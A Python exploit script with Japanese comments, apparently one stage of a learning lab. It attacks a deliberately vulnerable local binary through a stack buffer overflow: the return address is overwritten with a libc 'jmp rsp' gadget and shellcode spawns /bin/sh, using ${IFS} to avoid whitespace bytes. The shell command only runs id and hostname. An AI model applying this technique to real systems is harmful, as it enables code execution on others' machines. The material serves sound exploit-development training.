"""hello_vuln (scanf("%s") のスタックバッファオーバーフロー) に対する PoC 攻撃コード（exploit.py の段階）。

戦略:
  - 保護を外してビルドした hello_vuln を対象にする
      cc -fno-stack-protector -no-pie -z execstack -g -O0 -o hello_vuln hello.c
  - NX 無効(実行可能スタック)なので、スタック上に置いたシェルコードを実行する。
  - スタックの絶対アドレスは知らなくてよい:
    main の `ret` 直後は RSP がシェルコードの先頭を指すので、
    戻りアドレスを libc 内の `jmp rsp` ガジェットにすれば RSP=シェルコードへ飛ぶ。
  - scanf("%s") は空白(0x09,0x0a,0x0b,0x0c,0x0d,0x20)で入力が切れるため、
    ペイロード全体にこれらのバイトを含めてはならない。
      * コマンド文字列にスペースを使えないので ${IFS} で代用している。

注意: 学習・検証目的のみ。自分が管理する環境でのみ使用すること。
"""
from .common import *

from . import marker as stage_marker


# ---- 設定 -------------------------------------------------------------

BINARY = "hello_vuln"
# OFFSET = 264 は common.OFFSET を共有（buf[256] + 保存 RBP[8]）
# 起動した /bin/sh に実行させるコマンド(空白禁止 → ${IFS} でスペースを表現)
CMD = "id;hostname;echo${IFS}PWNED_BY_HELLO_EXPLOIT"
# ----------------------------------------------------------------------




def find_jmp_rsp(libc):
    """libc 内の `jmp rsp` ガジェットのうち、アドレスに空白バイトを含まないものを返す。"""
    with context.local(arch="amd64", os="linux"):
        needle = asm("jmp rsp")  # ff e4
    for addr in libc.search(needle):           # 既にリベース済みアドレス
        if not any(b in WS for b in p64(addr)):
            return addr
    log.failure("空白バイトを含まない jmp rsp ガジェットが見つかりませんでした")
    return None


def main():
    # この題材はアドレスをリークしないので、検証用に ASLR を止めて起動する。
    # aarch64 ホストでは qemu 越しになるため、ヘルパーが `setarch -R` で代用する
    # （実測: ゲストの SP と libc の配置が 3 回とも一致した）。
    io = spawn(BINARY)
    libc = libc_for(io.pid)             # qemu プロセスの maps から libc のベースを取る
    log.info("libc base = %#x", libc.address)

    jmp_rsp = find_jmp_rsp(libc)
    if jmp_rsp is None:
        io.close()
        return False
    log.info("jmp rsp   = %#x", jmp_rsp)

    with context.local(arch="amd64", os="linux"):
        shellcode = asm(shellcraft.execve("/bin/sh", ["/bin/sh", "-c", CMD], 0))

    # 空白バイトが混じっていないか検査(混じると scanf %s でペイロードが切れる)
    bad = sorted({b for b in (p64(jmp_rsp) + shellcode) if b in WS})
    if bad:
        log.failure("ペイロードに空白バイトが含まれています: %r", bad)
        io.close()
        return False

    payload = flat_arch(
        b"A" * OFFSET,   # buf を埋めて保存 RBP まで上書き
        p64(jmp_rsp),    # 戻りアドレス → jmp rsp
        shellcode,       # RSP が指す位置 = ここから実行される
    )
    log.info("payload len = %d", len(payload))

    try:
        io.sendline(payload)   # トークン送出(末尾の改行でトークンを終端)
        io.shutdown("send")    # EOF → while ループ終了 → main が ret → シェルコード起動
        out = io.recvall(timeout=5)
    finally:
        io.close()
    if not out:
        log.warning("出力が空（タイムアウトの可能性）")
    # 先頭は buf のエコー(A...)。改行以降が起動したシェルの出力。
    body = out.split(b"\n", 1)[-1].decode(errors="replace").strip()
    log.success("起動した /bin/sh の出力:\n%s", body)
    # 台帳の marker（Lv1 は `uid=`）がシェルの出力に出たかで判定する。
    # ペイロードはシェルコードなので、題材の echo にはこの文字列は現れない。
    return stage_marker(1) in body


def run() -> bool:
    """段階を実行して成否だけを返す（CLI が RESULT 行を出す）。

    旧スクリプトの `main()` は「成功なら return 0 / 失敗なら return 1」のもの、
    何も返さず print で終わるもの、`sys.exit(0/1)` で終わるものが混在しているので、
    3つとも同じ意味に畳む（None は成功、SystemExit はそのコード）。
    """
    # main() は bool を返す（None を成功扱いにすると、何も判定していない段階が PASS する）
    return bool(main())
